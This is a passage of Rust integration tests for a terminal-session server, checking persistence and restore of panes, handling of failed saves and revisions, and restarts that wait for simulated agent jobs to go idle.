        serde_json::from_str::<serde_json::Value>(&stored(&durable))
            .ok()
            .and_then(|value| value["next_generation"].as_u64())
            .is_some_and(|generation| generation >= 8)
    });
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_pane_closed_while_its_restore_was_failing_is_not_written_back() -> io::Result<()> {
    use std::os::unix::fs::{DirBuilderExt, PermissionsExt};
    let directory = TestDirectory::new()?;
    let state = directory.0.join("state");
    fs::DirBuilder::new().mode(0o700).create(&state)?;
    let store = state.join("restore.json");
    {
        let owner = Owner::start(&directory.0, "first", &store, false)?;
        let _terminal = launch(&owner, &directory.0)?;
        wait_for("the session", || stored(&store).contains(&"47".repeat(16)));
    }
    // The marker directory exists beforehand, since the state directory is about to become
    // unwritable, and the marker is written into it while the restore is failing.
    let closed = state.join("closed");
    fs::create_dir(&closed)?;
    let marker = closed.join("47".repeat(16));
    fs::set_permissions(&state, fs::Permissions::from_mode(0o500))?;
    let owner = Owner::start(&directory.0, "second", &store, true);
    fs::write(&marker, "")?;
    fs::set_permissions(&state, fs::Permissions::from_mode(0o700))?;
    let owner = owner?;
    wait_for("the marker to be consumed after the retry", || !marker.exists());
    let mut terminal = attach(&owner)?;
    let (kind, payload) = receive(&mut terminal)?;
    assert_eq!(kind, END);
    assert_eq!(payload, b"No live terminal session matches this identifier");
    assert!(!stored(&store).contains(&"47".repeat(16)), "the closed pane was not written back");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_saved_run_that_arrives_while_another_runs_stays_pending_when_the_first_finishes() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let _terminal = launch(&owner, &work)?;
    let command = "echo s > started; sleep 1; echo x >> runs";
    assert_eq!(
        set_restore(&owner, &format!(r#"{{"command":"{command}","run":true,"rearm":"run-1","revision":1}}"#))?,
        b"Terminal restore saved"
    );
    wait_for("the first run to start", || work.join("started").exists());
    // The app saves the same conversation as a new run while the first is still going.
    assert_eq!(
        set_restore(&owner, &format!(r#"{{"command":"{command}","rearm":"run-2","revision":2}}"#))?,
        b"Terminal restore saved"
    );
    wait_for("the first run to be recorded", || stored(&store).contains("completed_command"));
    let value: serde_json::Value = serde_json::from_str(&stored(&store)).expect("json");
    let spec = &value["sessions"][0];
    assert_eq!(spec["completed_rearm"], "run-1");
    assert_eq!(spec["command_rearm"], "run-2", "the newer run is still pending");
    assert_eq!(spec["command"], command);
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_new_controller_is_not_held_to_the_old_controllers_revisions() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let _terminal = launch(&owner, &directory.0)?;
    assert_eq!(
        set_restore(&owner, r#"{"command":"echo from-a","revision":50}"#)?,
        b"Terminal restore saved"
    );
    // Client B attaches and takes control.
    let other = [75u8; 16];
    let mut b = owner.connect()?;
    send(&mut b, VIEW_ATTACH, &[&SESSION[..], &other[..]].concat())?;
    expect_ready(&mut b)?;
    let (kind, control) = receive(&mut b)?;
    assert_eq!(kind, 0x84);
    send(&mut b, 7, &control[..24])?;
    let (kind, control) = receive(&mut b)?;
    assert_eq!(kind, 0x84);
    assert_eq!(&control[..16], &other[..], "B now controls the pane");
    // B starts from its own revisions, so a clear numbered 1 is the newest thing it has said.
    let mut request = owner.connect()?;
    send(&mut request, SET_RESTORE, &[&SESSION[..], &other[..], br#"{"revision":1}"#[..].as_ref()].concat())?;
    assert_eq!(receive(&mut request)?, (END, b"Terminal restore saved".to_vec()));
    assert!(!stored(&store).contains("echo from-a"), "B's clear took effect");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_run_request_whose_save_failed_arms_nothing() -> io::Result<()> {
    use std::os::unix::fs::{DirBuilderExt, PermissionsExt};
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let state = directory.0.join("state");
    fs::DirBuilder::new().mode(0o700).create(&state)?;
    let store = state.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let _terminal = launch(&owner, &work)?;
    wait_for("the session", || stored(&store).contains(&"47".repeat(16)));
    fs::set_permissions(&state, fs::Permissions::from_mode(0o500))?;
    let reply = set_restore(&owner, r#"{"command":"echo x >> runs","run":true,"rearm":"r1"}"#)?;
    fs::set_permissions(&state, fs::Permissions::from_mode(0o700))?;
    assert_ne!(reply, b"Terminal restore saved".to_vec(), "the client was told it failed");
    thread::sleep(Duration::from_millis(1500));
    assert_eq!(runs(&work, "runs"), 0, "a request that failed must not type into the shell");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_stop_whose_save_failed_leaves_the_pane_running_and_can_be_repeated() -> io::Result<()> {
    use std::os::unix::fs::{DirBuilderExt, PermissionsExt};
    let directory = TestDirectory::new()?;
    let state = directory.0.join("state");
    fs::DirBuilder::new().mode(0o700).create(&state)?;
    let store = state.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let mut terminal = launch(&owner, &directory.0)?;
    wait_for("the session", || stored(&store).contains(&"47".repeat(16)));
    fs::set_permissions(&state, fs::Permissions::from_mode(0o500))?;
    send(&mut terminal, STOP, &[])?;
    let failed = receive_end(&mut terminal)?;
    assert!(String::from_utf8_lossy(&failed).contains("Try again"), "{}", String::from_utf8_lossy(&failed));
    // The shell is still there to stop again.
    let mut again = attach(&owner)?;
    expect_ready(&mut again)?;
    fs::set_permissions(&state, fs::Permissions::from_mode(0o700))?;
    send(&mut again, STOP, &[])?;
    assert_eq!(receive_end(&mut again)?, b"Terminal session stopped");
    assert!(!stored(&store).contains(&"47".repeat(16)));
    Ok(())
}

/// The saved pane, parsed. A store that vanished, or one that lost the pane, is not a pane whose
/// command is finished.
fn pane_spec(store: &Path) -> Option<serde_json::Value> {
    let value: serde_json::Value = serde_json::from_str(&stored(store)).ok()?;
    value["sessions"]
        .as_array()?
        .iter()
        .find(|spec| spec["session"] == "47".repeat(16))
        .cloned()
}

fn assert_pane_finished(store: &Path) {
    let spec = pane_spec(store).expect("the pane must still be saved");
    assert!(spec.get("completed_command").is_some(), "its completion is recorded: {spec}");
    assert!(spec.get("command").is_none(), "and nothing is left pending: {spec}");
}

fn launch_ids(owner: &Owner, directory: &Path, session: u8, client: u8) -> io::Result<UnixStream> {
    let shell = integrated_env(owner)?;
    let mut socket = owner.connect()?;
    let mut payload = [[session; 16], [client; 16]].concat();
    payload.extend(
        format!(
            r#"{{"shell":"/bin/sh","arguments":["-i"],"cwd":"{}","environment":{{"MYTERM_TEST":"kept"{shell}}}}}"#,
            directory.display()
        )
        .as_bytes(),
    );
    send(&mut socket, LAUNCH, &payload)?;
    expect_ready(&mut socket)?;
    Ok(socket)
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_pane_that_waits_for_room_keeps_its_place_and_its_retry() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    {
        let owner = Owner::start(&directory.0, "first", &store, false)?;
        let _a = launch_ids(&owner, &directory.0, 71, 72)?;
        let _b = launch_ids(&owner, &directory.0, 81, 82)?;
        wait_for("both panes", || {
            stored(&store).contains(&"47".repeat(16)) && stored(&store).contains(&"51".repeat(16))
        });
    }
    // Room for one shell only. The other is not dropped from the saved state, is not "missing",
    // and is started once there is room.
    let server = Server::bind(&directory.0.join("second"), |_| Ok(()), Shell::for_test())?
        .with_restore_store(store.clone())
        .with_run_directory(directory.0.clone())
        .with_restore_timing(fast_timing())
        .with_session_limit(1);
    let owner = Owner::run(directory.0.join("second"), server, true)?;
    let mut live = None;
    let mut waiting = None;
    for (session, client) in [(71u8, 72u8), (81, 82)] {
        let mut socket = owner.connect()?;
        send(&mut socket, VIEW_ATTACH, &[[session; 16], [client; 16]].concat())?;
        let (kind, payload) = receive(&mut socket)?;
        if kind == READY {
            live = Some((session, client, socket));
        } else {
            assert_eq!(kind, END);
            assert_eq!(payload, crate::server::RESTORE_UNAVAILABLE.as_bytes(), "waiting, not missing");
            waiting = Some((session, client));
        }
    }
    let (live_session, live_client, mut live_socket) = live.expect("one pane is live");
    let (waiting_session, waiting_client) = waiting.expect("the other pane waits for room");
    assert!(
        stored(&store).contains(&"47".repeat(16)) && stored(&store).contains(&"51".repeat(16)),
        "neither is dropped from the saved state"
    );
    // Stopping the live pane makes room, and the waiting one is started by the retry.
    let _ = (live_session, live_client);
    receive(&mut live_socket)?; // its control state
    send(&mut live_socket, STOP, &[])?;
    assert_eq!(receive_end(&mut live_socket)?, b"Terminal session stopped");
    wait_for("the waiting pane to start", || {
        owner
            .connect()
            .and_then(|mut socket| {
                send(&mut socket, VIEW_ATTACH, &[[waiting_session; 16], [waiting_client; 16]].concat())?;
                receive(&mut socket)
            })
            .is_ok_and(|(kind, _)| kind == READY)
    });
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_command_already_saved_under_one_identity_runs_under_that_identity() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let _terminal = launch(&owner, &work)?;
    assert_eq!(
        set_restore(&owner, r#"{"command":"echo x >> runs","rearm":"r1","revision":1}"#)?,
        b"Terminal restore saved"
    );
    // A later request asks for it to run, without naming the run again.
    assert_eq!(
        set_restore(&owner, r#"{"command":"echo x >> runs","run":true,"revision":2}"#)?,
        b"Terminal restore saved"
    );
    wait_for("the command", || runs(&work, "runs") == 1);
    wait_for("the run to be recorded", || {
        pane_spec(&store).is_some_and(|spec| spec.get("completed_command").is_some())
    });
    let spec = pane_spec(&store).expect("pane");
    assert_eq!(spec["completed_rearm"], "r1", "the run finished under the identity it was saved with");
    assert!(spec.get("command").is_none(), "so nothing stays pending to run again");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_failed_clear_leaves_the_pending_command_and_is_not_saved_later() -> io::Result<()> {
    use std::os::unix::fs::{DirBuilderExt, PermissionsExt};
    let directory = TestDirectory::new()?;
    let state = directory.0.join("state");
    fs::DirBuilder::new().mode(0o700).create(&state)?;
    let store = state.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let _terminal = launch(&owner, &directory.0)?;
    assert_eq!(set_restore(&owner, r#"{"command":"echo keep","revision":1}"#)?, b"Terminal restore saved");
    wait_for("the command", || stored(&store).contains("echo keep"));
    fs::set_permissions(&state, fs::Permissions::from_mode(0o500))?;
    let reply = set_restore(&owner, r#"{"revision":2}"#)?;
    assert_ne!(reply, b"Terminal restore saved".to_vec(), "the client was told it failed");
    // The periodic writer gets its chances, now and once storage is back.
    thread::sleep(Duration::from_millis(500));
    fs::set_permissions(&state, fs::Permissions::from_mode(0o700))?;
    thread::sleep(Duration::from_millis(700));
    assert!(stored(&store).contains("echo keep"), "the failed clear was never persisted");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_completed_reply_is_only_given_once_the_completion_is_on_disk() -> io::Result<()> {
    use std::os::unix::fs::{DirBuilderExt, PermissionsExt};
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let state = directory.0.join("state");
    fs::DirBuilder::new().mode(0o700).create(&state)?;
    let store = state.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let _terminal = launch(&owner, &work)?;
    // The command finishes only when told to, which is after storage has gone, so nothing can be
    // saved ahead of that.
    let command = "echo s > started; while [ ! -e go ]; do sleep 0.05; done; echo x >> runs";
    assert_eq!(
        set_restore(&owner, &format!(r#"{{"command":"{command}","run":true,"rearm":"run-1","revision":1}}"#))?,
        b"Terminal restore saved"
    );
    wait_for("the run to start", || work.join("started").exists());
    fs::set_permissions(&state, fs::Permissions::from_mode(0o500))?;
    fs::write(work.join("go"), "")?;
    wait_for("the run to finish", || runs(&work, "runs") == 1);
    thread::sleep(Duration::from_millis(500));
    let repeat = format!(r#"{{"command":"{command}","rearm":"run-1","revision":2}}"#);
    assert_ne!(
        set_restore(&owner, &repeat)?,
        b"Terminal restore completed".to_vec(),
        "not told it is finished while a restart could still run it again"
    );
    fs::set_permissions(&state, fs::Permissions::from_mode(0o700))?;
    wait_for("the completion to reach disk", || {
        pane_spec(&store).is_some_and(|spec| spec.get("completed_command").is_some())
    });
    assert_eq!(set_restore(&owner, &repeat)?, b"Terminal restore completed");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_restore_retry_that_cannot_read_the_state_keeps_waiting_panes_and_tries_again() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    {
        let owner = Owner::start(&directory.0, "first", &store, false)?;
        let _a = launch_ids(&owner, &directory.0, 71, 72)?;
        let _b = launch_ids(&owner, &directory.0, 81, 82)?;
        wait_for("both panes", || {
            stored(&store).contains(&"47".repeat(16)) && stored(&store).contains(&"51".repeat(16))
        });
    }
    let mut server = Server::bind(&directory.0.join("second"), |_| Ok(()), Shell::for_test())?
        .with_restore_store(store.clone())
        .with_run_directory(directory.0.clone())
        .with_restore_timing(fast_timing())
        .with_session_limit(1);
    server.restore_saved_sessions();
    server.persist_restore_state(true);
    // The first two reads after startup fail, as they would if the state were briefly unreadable.
    server.fail_next_restore_loads(2);
    let owner = Owner::run(directory.0.join("second"), server, false)?;
    let attach_pane = |session: u8, client: u8| -> io::Result<(u8, Vec<u8>, UnixStream)> {
        let mut socket = owner.connect()?;
        send(&mut socket, VIEW_ATTACH, &[[session; 16], [client; 16]].concat())?;
        let (kind, payload) = receive(&mut socket)?;
        Ok((kind, payload, socket))
    };
    let (first, second) = (attach_pane(71, 72)?, attach_pane(81, 82)?);
    let (mut live, waiting) = if first.0 == READY { (first, (81u8, 82u8)) } else { (second, (71, 72)) };
    receive(&mut live.2)?;
    send(&mut live.2, STOP, &[])?;
    receive_end(&mut live.2)?;
    // Through the failed reads the pane is only ever "waiting", never "gone", and it starts.
    wait_for("the pane to start once the state can be read", || {
        let (kind, payload, _) = attach_pane(waiting.0, waiting.1).expect("attach");
        assert!(
            kind == READY || payload == crate::server::RESTORE_UNAVAILABLE.as_bytes(),
            "waiting is the only other answer: {:?}",
            String::from_utf8_lossy(&payload)
        );
        kind == READY
    });
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_waiting_pane_that_expires_is_not_written_back() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    {
        let owner = Owner::start(&directory.0, "first", &store, false)?;
        let _a = launch_ids(&owner, &directory.0, 71, 72)?;
        let _b = launch_ids(&owner, &directory.0, 81, 82)?;
        wait_for("both panes", || {
            stored(&store).contains(&"47".repeat(16)) && stored(&store).contains(&"51".repeat(16))
        });
    }
    let server = Server::bind(&directory.0.join("second"), |_| Ok(()), Shell::for_test())?
        .with_restore_store(store.clone())
        .with_run_directory(directory.0.clone())
        .with_restore_timing(slow_retry())
        .with_session_limit(1);
    let owner = Owner::run(directory.0.join("second"), server, true)?;
    let mut live = None;
    let mut waiting = None;
    for (session, client) in [(71u8, 72u8), (81, 82)] {
        let mut socket = owner.connect()?;
        send(&mut socket, VIEW_ATTACH, &[[session; 16], [client; 16]].concat())?;
        let (kind, _) = receive(&mut socket)?;
        if kind == READY { live = Some(socket) } else { waiting = Some(hex_of(session)) }
    }
    let mut live = live.expect("a live pane");
    let waiting = waiting.expect("a waiting pane");
    receive(&mut live)?;
    send(&mut live, STOP, &[])?;
    receive_end(&mut live)?;
    // Room has appeared, and before the retry reads the file, the waiting pane's saved age is
    // found to have run out. (The owner's own copy is the authority until its next read, so the
    // file is edited after the stop's save and before the retry.)
    let mut value: serde_json::Value = serde_json::from_str(&stored(&store)).expect("json");
    for spec in value["sessions"].as_array_mut().expect("sessions") {
        if spec["session"] == waiting.as_str() {
            spec["saved_at"] = serde_json::json!(1);
        }
    }
    fs::write(&store, value.to_string())?;
    wait_for("the expired pane to leave the saved state", || {
        !stored(&store).contains(&waiting)
    });
    Ok(())
}

fn slow_retry() -> RestoreTiming {
    RestoreTiming {
        restore_retry: Duration::from_secs(2),
        ..fast_timing()
    }
}

fn hex_of(byte: u8) -> String {
    format!("{byte:02x}").repeat(16)
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_revision_that_could_not_be_saved_does_not_make_later_ones_stale() -> io::Result<()> {
    use std::os::unix::fs::{DirBuilderExt, PermissionsExt};
    let directory = TestDirectory::new()?;
    let state = directory.0.join("state");
    fs::DirBuilder::new().mode(0o700).create(&state)?;
    let store = state.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let _terminal = launch(&owner, &directory.0)?;
    wait_for("the session", || stored(&store).contains(&"47".repeat(16)));
    fs::set_permissions(&state, fs::Permissions::from_mode(0o500))?;
    let failed = set_restore(&owner, r#"{"command":"echo five","revision":5}"#)?;
    fs::set_permissions(&state, fs::Permissions::from_mode(0o700))?;
    assert_ne!(failed, b"Terminal restore saved".to_vec());
    // A lower revision after the failure is still the newest thing that was actually saved.
    assert_eq!(
        set_restore(&owner, r#"{"command":"echo three","revision":3}"#)?,
        b"Terminal restore saved"
    );
    assert!(stored(&store).contains("echo three"), "it was applied, not ignored as stale");
    Ok(())
}

const RESTART_SERVER: u8 = 23;
const RESTART_STATUS: u8 = 0x8d;

fn restart_reply(owner: &Owner, client: &[u8], body: &str) -> io::Result<(u8, Vec<u8>)> {
    let mut socket = owner.connect()?;
    send(&mut socket, RESTART_SERVER, &[client, body.as_bytes()].concat())?;
    receive(&mut socket)
}

/// The state and busy count the owner reports after `action`.
fn restart_action(owner: &Owner, action: &str) -> io::Result<(String, u64)> {
    let (kind, payload) = restart_reply(owner, &[0; 16], &format!(r#"{{"action":"{action}"}}"#))?;
    assert_eq!(kind, RESTART_STATUS, "{}", String::from_utf8_lossy(&payload));
    let status: serde_json::Value = serde_json::from_slice(&payload)?;
    Ok((
        status["state"].as_str().expect("a state").to_owned(),
        status["busy"].as_u64().expect("a busy count"),
    ))
}

/// Runs a foreground job that stands in for an agent: it announces itself, then prints an agent
/// report for each line it is given. The shell is not in the foreground while it runs, which is
/// what tells the owner an agent is really there.
fn start_agent(terminal: &mut UnixStream) -> io::Result<()> {
    start_agent_with(terminal, "sh -c")
}

/// `launcher` runs the job, `exec /bin/zsh -c` among them, which makes the shell's own process
/// the agent.
fn start_agent_with(terminal: &mut UnixStream, launcher: &str) -> io::Result<()> {
    let job = "echo agent-$((1+1))-up; while read next; do printf \"\\033]7337;agent=claude;event=$next;session=abc\\007\"; echo reported-$((1+1))-$next; done";
    send(terminal, 3, format!("{launcher} '{job}'\n").as_bytes())?;
    read_until(terminal, "agent-2-up\r\n")?;
    Ok(())
}

/// Has the agent report `event`, and returns once the owner has read it. Not for a report that
/// makes the owner restart, which stops the shell before it can answer.
fn report_agent(terminal: &mut UnixStream, event: &str) -> io::Result<()> {
    send_agent_report(terminal, event)?;
    read_until(terminal, &format!("reported-2-{event}\r\n"))?;
    Ok(())
}

fn send_agent_report(terminal: &mut UnixStream, event: &str) -> io::Result<()> {
    send(terminal, 3, format!("{event}\n").as_bytes())
}

fn busy_agents(owner: &Owner) -> u64 {
    restart_action(owner, "status").map_or(0, |(_, busy)| busy)
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_status_request_counts_working_and_waiting_agents_and_changes_nothing() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    assert_eq!(restart_action(&owner, "status")?, ("none".into(), 0));
    let mut terminal = launch(&owner, &directory.0)?;
    start_agent(&mut terminal)?;
    assert_eq!(restart_action(&owner, "status")?, ("none".into(), 0));
    report_agent(&mut terminal, "working")?;
    assert_eq!(restart_action(&owner, "status")?, ("none".into(), 1));
    report_agent(&mut terminal, "awaitingInput")?;
    assert_eq!(restart_action(&owner, "status")?, ("none".into(), 1));
    // A session that starts again mid-turn, as one does while compacting, reports ready.
    report_agent(&mut terminal, "ready")?;
    assert_eq!(restart_action(&owner, "status")?, ("none".into(), 1));
    report_agent(&mut terminal, "finished")?;
    assert_eq!(restart_action(&owner, "status")?, ("none".into(), 0));
    report_agent(&mut terminal, "working")?;
    report_agent(&mut terminal, "exited")?;
    assert_eq!(restart_action(&owner, "status")?, ("none".into(), 0));
    assert!(owner.restart_has_not_happened());
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn an_agent_started_with_exec_is_busy_although_it_holds_the_shells_group() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let mut terminal = launch(&owner, &directory.0)?;
    // /bin/sh runs as bash here, so zsh is a different program, so the shell's process visibly changes.
    start_agent_with(&mut terminal, "exec /bin/zsh -c")?;
    report_agent(&mut terminal, "working")?;
    assert_eq!(restart_action(&owner, "status")?, ("none".into(), 1));
    report_agent(&mut terminal, "finished")?;
    assert_eq!(restart_action(&owner, "status")?, ("none".into(), 0));
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_shell_that_never_announces_a_prompt_is_judged_by_the_foreground_rule_alone() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    // Without the startup integration there is no first prompt, so no baseline program to compare.
    let mut terminal = launch_with(&owner, &directory.0, "/bin/sh", "")?;
    start_agent_with(&mut terminal, "exec /bin/zsh -c")?;
    report_agent(&mut terminal, "working")?;
    assert_eq!(restart_action(&owner, "status")?, ("none".into(), 0));
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_pane_whose_output_is_not_being_read_keeps_the_restart_waiting() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let mut terminal = launch(&owner, &directory.0)?;
    // More output than the owner will queue for a client that is not reading, so the rest, which
    // could hold a report that the agent started working, stays unread in the terminal.
    send(&mut terminal, 3, b"yes | head -c 3000000\n")?;
    thread::sleep(Duration::from_millis(800));
    assert_eq!(restart_action(&owner, "whenIdle")?, ("waiting".into(), 0));
    thread::sleep(Duration::from_millis(2000));
    assert_eq!(restart_action(&owner, "status")?.0, "waiting");
    assert!(owner.restart_has_not_happened());

    terminal.set_read_timeout(Some(Duration::from_millis(400)))?;
    while receive(&mut terminal).is_ok() {}
    assert_eq!(owner.wait_for_restart().stopped, 1);
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_status_carries_the_owner_pid() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let (kind, payload) = restart_reply(&owner, &[0; 16], r#"{"action":"status"}"#)?;
    assert_eq!(kind, RESTART_STATUS);
    let status: serde_json::Value = serde_json::from_slice(&payload)?;
    assert_eq!(status["ownerPid"], std::process::id());
    assert!(status.get("error").is_none());
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn an_agent_that_was_killed_does_not_keep_the_restart_waiting() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let mut terminal = launch(&owner, &directory.0)?;
    start_agent(&mut terminal)?;
    report_agent(&mut terminal, "working")?;
    assert_eq!(restart_action(&owner, "whenIdle")?, ("waiting".into(), 1));
    // Interrupting the job leaves the last report as `working`, with the prompt back.
    send(&mut terminal, 3, &[3])?;
    wait_for("the shell to have its prompt back", || busy_agents(&owner) == 0);
    let report = owner.wait_for_restart();
    assert_eq!(report.stopped, 1);
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_restart_waits_for_a_working_agent_and_runs_when_it_finishes() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let mut terminal = launch(&owner, &directory.0)?;
    start_agent(&mut terminal)?;
    report_agent(&mut terminal, "working")?;

    assert_eq!(restart_action(&owner, "whenIdle")?, ("waiting".into(), 1));
    // A repeat leaves the pending restart alone.
    assert_eq!(restart_action(&owner, "whenIdle")?, ("waiting".into(), 1));
    thread::sleep(Duration::from_millis(1500));
    assert_eq!(restart_action(&owner, "status")?, ("waiting".into(), 1));
    assert!(owner.restart_has_not_happened());

    send_agent_report(&mut terminal, "finished")?;
    let report = owner.wait_for_restart();
    assert_eq!(report.stopped, 1);
    assert_eq!(report.busy_agents, 0);
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn an_idle_restart_is_only_committed_after_the_agents_stay_idle() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let _terminal = launch(&owner, &directory.0)?;
    let asked = Instant::now();
    assert_eq!(restart_action(&owner, "whenIdle")?, ("waiting".into(), 0));
    assert!(owner.restart_has_not_happened());
    assert_eq!(owner.wait_for_restart().stopped, 1);
    assert!(asked.elapsed() >= Duration::from_millis(900), "{:?}", asked.elapsed());
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn restart_now_does_not_wait_for_a_busy_agent() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let mut terminal = launch(&owner, &directory.0)?;
    start_agent(&mut terminal)?;
    report_agent(&mut terminal, "working")?;
    assert_eq!(restart_action(&owner, "whenIdle")?, ("waiting".into(), 1));
    assert_eq!(restart_action(&owner, "now")?, ("restarting".into(), 1));
    let report = owner.wait_for_restart();
    assert_eq!((report.busy_agents, report.stopped), (1, 1));
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn cancel_clears_a_waiting_restart() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let mut terminal = launch(&owner, &directory.0)?;
    start_agent(&mut terminal)?;
    report_agent(&mut terminal, "working")?;
    assert_eq!(restart_action(&owner, "whenIdle")?, ("waiting".into(), 1));
    assert_eq!(restart_action(&owner, "cancel")?, ("none".into(), 1));
    report_agent(&mut terminal, "finished")?;
    thread::sleep(Duration::from_millis(1500));
    assert_eq!(restart_action(&owner, "status")?, ("none".into(), 0));
    assert!(owner.restart_has_not_happened());
    // Nothing was pending, so cancelling again is harmless.
    assert_eq!(restart_action(&owner, "cancel")?, ("none".into(), 0));
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_restart_ends_background_jobs_that_have_groups_of_their_own() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let mut terminal = launch(&owner, &directory.0)?;
    // An interactive shell gives a background job its own process group, and the hangup to the
    // shell's group does not reach it.
    send(&mut terminal, 3, b"set +H\n")?;
    send(&mut terminal, 3, b"sleep 200 & echo job-$((1+1))-$!-end$((1+1))\n")?;
    let output = read_until(&mut terminal, "-end2\r\n")?;
    let pid: libc::pid_t = output
        .split("job-2-")
        .nth(1)
        .and_then(|rest| rest.split("-end2").next())
        .and_then(|digits| digits.trim().parse().ok())
        .expect("the background job's pid");
    assert_eq!(unsafe { libc::kill(pid, 0) }, 0, "the job is running");
    assert_eq!(restart_action(&owner, "now")?.0, "restarting");
    let report = owner.wait_for_restart();
    assert_eq!(report.abandoned, 0);
    let gone = unsafe { libc::kill(pid, 0) } == -1
        && io::Error::last_os_error().raw_os_error() == Some(libc::ESRCH);
    assert!(gone, "the background job survived the restart");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_restart_keeps_the_saved_panes_and_the_next_owner_restores_the_same_ids() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let work = directory.0.join("agent-folder");
    fs::create_dir(&work)?;
    {
        let owner = Owner::start(&directory.0, "first", &store, false)?;
        let _first = launch(&owner, &work)?;
        let _second = launch_ids(&owner, &work, 81, 82)?;
        assert_eq!(
            set_restore(&owner, r#"{"command":"printf 'resumed-%s\\n' \"${PWD##*/}\""}"#)?,
            b"Terminal restore saved"
        );
        wait_for("both panes to be saved", || {
            stored(&store).contains(&"47".repeat(16)) && stored(&store).contains(&"51".repeat(16))
        });
        assert_eq!(restart_action(&owner, "now")?.0, "restarting");
        let report = owner.wait_for_restart();
        assert_eq!((report.stopped, report.forced, report.abandoned), (2, 0, 0));
        // The shells are gone and nobody was told the panes ended, so both are still saved.
        let saved = stored(&store);
        assert!(saved.contains(&"47".repeat(16)) && saved.contains(&"51".repeat(16)), "{saved}");
